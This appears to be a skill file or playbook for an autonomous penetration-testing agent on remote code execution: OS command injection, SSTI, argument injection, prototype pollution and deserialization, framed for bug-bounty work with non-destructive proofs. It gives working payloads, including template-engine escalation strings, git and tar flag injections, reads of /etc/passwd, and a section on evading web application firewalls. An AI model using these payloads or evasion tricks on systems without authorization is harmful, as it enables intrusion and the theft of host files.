---
name: rce
description: Remote Code Execution (RCE) testing covering OS command injection, SSTI, dynamic evaluation, Server-Side Prototype Pollution, and argument injection
class: rce
recipe: rce
tier: core
display_name: RCE (Remote Code Execution / Command Injection / SSTI / Deserialization)
cwe:
- 78
- 94
- 95
- 1336
- 502
keywords:
- rce
- remote code execution
- command injection
- code injection
- ssti
- template injection
- deserialization
closure: every execution sink (command, template, deserialization) shows allowlisting or context isolation on reachable paths, or execution is proven
---
# Remote Code Execution (RCE) Specialist Playbook

Remote Code Execution is the most critical vulnerability class in web applications and cloud architectures, granting an attacker arbitrary code execution on the underlying host, container, or serverless function. On modern bug bounty platforms (HackerOne, Bugcrowd, YesWeHack), RCE findings consistently command the highest bounty tiers ($5,000–$50,000+).

Modern web architectures rarely contain trivial `system($_GET['cmd'])` sinks. High-paying RCE vulnerabilities today manifest through:
1. **OS Command Injection in System Tool Wrappers** (`git`, `tar`, `curl`, `wkhtmltopdf`, `ffmpeg`, `imagemagick`).
2. **Server-Side Template Injection (SSTI)** in rich document/email/dashboard renderers (Jinja2, Twig, Freemarker, Thymeleaf, SpEL).
3. **CLI Argument & Flag Injection** (bypassing array-based `execve` execution without a shell).
4. **Server-Side Prototype Pollution (SSPP) to RCE** in Node.js environments.
5. **Insecure Deserialization & Dynamic Code Evaluation** (Python pickle, YAML unsafe load, Jackson polymorphic types).
6. **React Server Components (RSC) & Server Action Execution Flaws**.

As an autonomous penetration testing agent, your objective is to discover, safely prove with deterministic mathematical or timing certainty, and document RCE vulnerabilities without causing system instability, file deletion, or denial of service.

---

## Core Rules for the Agent

1. **Zero Destructive Actions**:
   NEVER execute destructive shell commands (`rm`, `mkfs`, `dd`, `kill`, `shutdown`, or overwriting system files). All proofs of execution MUST be safe, non-destructive, and reversible.
2. **Deterministic Mathematical & Timing Oracles (No Ambiguous 500s)**:
   An HTTP `500 Internal Server Error` is NOT proof of code execution. You MUST prove that the underlying interpreter evaluated your injected code using:
   - **Arithmetic Subshell Evaluation**: Injecting `$((7919*8191))` and observing the product `64864529` in the response via `verify_canary_or_math`.
   - **Statistical Timing Delays**: Injecting controlled sleep commands (e.g. `sleep 5` vs `sleep 0`) and proving delay using `verify_timing_differential` to mathematically rule out network latency.
   - **Non-Destructive Identity Commands**: Safely reading `id`, `whoami`, or `uname -a`.
3. **Capture Exact HTTP Exchange IDs**:
   Record Caido request IDs for baseline, injected, and control requests to populate `http_exchange_ids` when filing `create_vulnerability_report`.

---

## 1. High-Value Target Attack Surfaces

| Category | Typical Endpoints & Sinks | Vulnerable Mechanism |
| :--- | :--- | :--- |
| **System Tool Wrappers** | Diagnostic tools (`ping`, `nslookup`, `traceroute`, `whois`); document/PDF generators (`wkhtmltopdf`, `pandoc`, `weasyprint`); media processors (`ffmpeg`, `imagemagick`); compression utilities (`tar`, `zip`, `gzip`). | Unsanitized concatenation into shell commands or lack of `--` delimiter before user-controlled filenames. |
| **Server-Side Templates** | Invoice generators, notification email editors, profile banners, search summaries rendered via Jinja2, Twig, Freemarker, Thymeleaf, Pebble, or EJS. | User input concatenated directly into template string rather than passed as context variable. |
| **CLI Argument Injection** | Endpoints calling binaries via array arguments (`subprocess.run(['git', 'clone', user_url])`). | Shell delimiters blocked, but user-controlled flags (`--config`, `--upload-pack`, `-o /dev/null`) alter execution flow. |
| **Dynamic Language Eval** | Formula calculators, dynamic sorting/filtering, custom scripting webhooks (`eval`, `exec`, `vm.runInContext`). | Direct execution of user-supplied expressions in Python, Node.js, PHP, or Ruby. |
| **Node.js Prototype Pollution** | JSON endpoints that merge user-controlled properties recursively into configuration objects. | Polluting `NODE_OPTIONS` or `shell` options leads to arbitrary script loading on next `child_process.fork/spawn`. |
| **Deserialization Sinks** | API endpoints accepting serialized state: Python pickle, YAML streams (`yaml.unsafe_load`), Java binary objects (`rO0...`), PHP `unserialize()`. | Unchecked object reconstruction executing magic methods (`__reduce__`, `readObject`). |

---

## 2. Autonomous Testing Methodology & Tool Orchestration

### Step 1: Targeted Differential Fuzzing via Custom Scripts
Never fire generic scanner payloads across parameters. Write a custom Python script in `/workspace` (using `httpx` or `requests`) to test candidate parameters with full control:
1. Precision probes:
   - Shell Delimiters: `;`, `|`, `&&`, `$()`, ```` ` ```` with unique canary echoes.
   - Subshell Arithmetic: `$(echo $((7919*8191)))` checking for `64864529`.
   - SSTI Math Probes: `{{77*88}}`, `${77*88}`, `#{77*88}`, `<%= 77*88 %>` checking for `6776` or `49`.
   - CLI Flags: `--help`, `--version` checking for command usage output.

### Step 2: OS Command Injection Verification

#### Scenario A: Output-Visible Execution (Deterministic Arithmetic Oracle)
1. Inject shell arithmetic into the target parameter:
   - Unix: `; echo $((7919*8191)) ;` or `| echo $((7919*8191))` or `$(echo $((7919*8191)))`
   - Inlined without spaces: `|echo$((7919*8191))` or `;id;`
   - Windows CMD: `& set /a 7919*8191 &`
2. Verify that `64864529` appears in the response body (and was absent from the baseline) using `verify_canary_or_math(probe_request_id="...", baseline_request_id="...", operand_a=7919, operand_b=8191)`.

#### Scenario B: Blind Execution (Statistical Timing Protocol)
When command output is not returned in the HTTP response:
1. **Establish Baseline Latency**:
   Send 3 requests with unmodified parameters to calculate mean baseline latency ($\mu$) and standard deviation ($\sigma$).
2. **Inject Controlled Sleep**:
   - Unix: `; sleep 5 ;` or `| sleep 5` or `$(sleep 5)` or `& sleep 5 &`
   - Windows: `& timeout /t 5 /nobreak &` or `& ping -n 6 127.0.0.1 &`
3. **Inject Control Probe (Zero Delay)**:
   Send `; sleep 0 ;` to ensure latency immediately returns to baseline ($\le \mu + \sigma$).
4. Call `verify_timing_differential(control_request_ids=[...], injected_request_ids=[...], expected_delay_ms=5000)` to mathematically certify blind execution.

### Step 3: Server-Side Template Injection (SSTI) to RCE
When user input is reflected within web templates:
1. **Polyglot & Engine Fingerprinting**:
   Inject arithmetic expressions to identify the engine:
   - `{{7*7}}` $\rightarrow$ `49` (Jinja2 / Twig / Nunjucks)
   - `{{7*'7'}}`:
     - Renders `49`: Twig (PHP)
     - Renders `7777777`: Jinja2 (Python)
   - `${7*7}` $\rightarrow$ `49` (Freemarker / Velocity / SpEL / Thymeleaf)
   - `<%= 7*7 %>` $\rightarrow$ `49` (ERB / EJS)
2. **Engine-Specific Safe Verification & Escalation**:
   - **Jinja2 (Python)**:
     ```jinja2
     {{ cycler.__init__.__globals__.os.popen('id').read() }}
     {{ lipsum.__globals__.__builtins__.__import__('os').popen('id').read() }}
     ```
   - **Twig (PHP)**:
     ```twig
     {{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
     ```
   - **Freemarker (Java)**:
     ```freemarker
     <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
     ```
   - **Spring SpEL (Java)**:
     ```spel
     ${T(java.lang.Runtime).getRuntime().exec("id")}
     ```

### Step 4: CLI Argument & Flag Injection (Direct `execve` Bypass)
When applications call binaries without a shell (`execve`, `subprocess.run([...])`), shell delimiters (`;`, `|`) are treated as literal strings and fail. Instead, inject CLI argument flags:
1. **Probe for Flag Acceptance**:
   - Inject `--help` or `--version`.
   - If the response includes binary usage banners (`Usage: [OPTIONS]`, `unrecognized option`, `flag provided but not defined`), argument injection is confirmed.
2. **Target-Specific Escalation**:
   - **`git clone` / `git archive`**: `--upload-pack="calc.exe"` or `--config core.pager="cat /etc/passwd"`.
   - **`curl` / `wget`**: `-o /tmp/shell.php` or `--config /path/to/file`.
   - **`tar`**: `--checkpoint=1 --checkpoint-action=exec=whoami`.
   - **`wkhtmltopdf` / Headless Chrome**: `--allow /etc/passwd` or `--remote-debugging-port=9222`.

### Step 5: Server-Side Prototype Pollution (SSPP) to RCE (Node.js)
In Node.js applications that merge user-supplied JSON:
1. Probe for prototype pollution:
   ```json
   {
     "__proto__": {
       "shell": "node",
       "NODE_OPTIONS": "--require /proc/self/environ"
     }
   }
   ```
2. Trigger an endpoint that spawns a child process (`child_process.fork`, `child_process.spawn`) and observe execution.

---

## 3. Defense Evasion & WAF Bypasses

When edge WAFs (Cloudflare, AWS WAF, Akamai) detect command strings:
1. **WAF Mutation & Evasion**:
   Craft evasion variants in your custom scripts (e.g. quote insertion `e'c'ho`, wildcard execution `/???/c?t`, concatenation).
2. **Whitespace Evasion**:
   - Use `${IFS}`: `echo${IFS}$((7919*8191))`
   - Use Bash Brace Expansion: `{echo,64864529}`
   - Use Redirection Operators: `cat</etc/passwd`
   - Use Newlines: `%0aecho 64864529%0a`
3. **Character Concatenation**:
   - Single Quotes: `w'h'o'a'm'i`
   - Double Quotes: `c"a"t /e"t"c/p"a"s"s"w"d`
   - Wildcards: `/???/??t /???/p??s??` (`/bin/cat /etc/passwd`)
4. **Zonal Transmutation**:
   Transmute JSON requests into `multipart/form-data` via `repeat_request(..., transmute_zone="multipart")`. Edge JSON inspection rules are bypassed while the backend process still receives the command string.

---

## 4. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard for bug bounty platforms:

- [ ] **Deterministic Proof**:
  - Reflected arithmetic evaluation verified with `verify_canary_or_math` (e.g. `64864529`).
  - OR statistical timing logs with `verify_timing_differential` (baseline vs 5s delay vs 0s control).
  - OR safe command output (`whoami`, `id`, `uname -a`).
- [ ] **Exact Mechanism Specified**: Document whether it is OS Command Injection, SSTI, CLI Argument Injection, or Dynamic Eval.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **Zero Disruption**: Ensure no files were deleted, corrupted, or denial-of-service triggered.
- [ ] **CWE Tagging**:
  - OS Command Injection: Set `cwe="CWE-78"`.
  - Code Injection / Eval: Set `cwe="CWE-94"`.
  - Template Injection (SSTI): Set `cwe="CWE-1336"`.
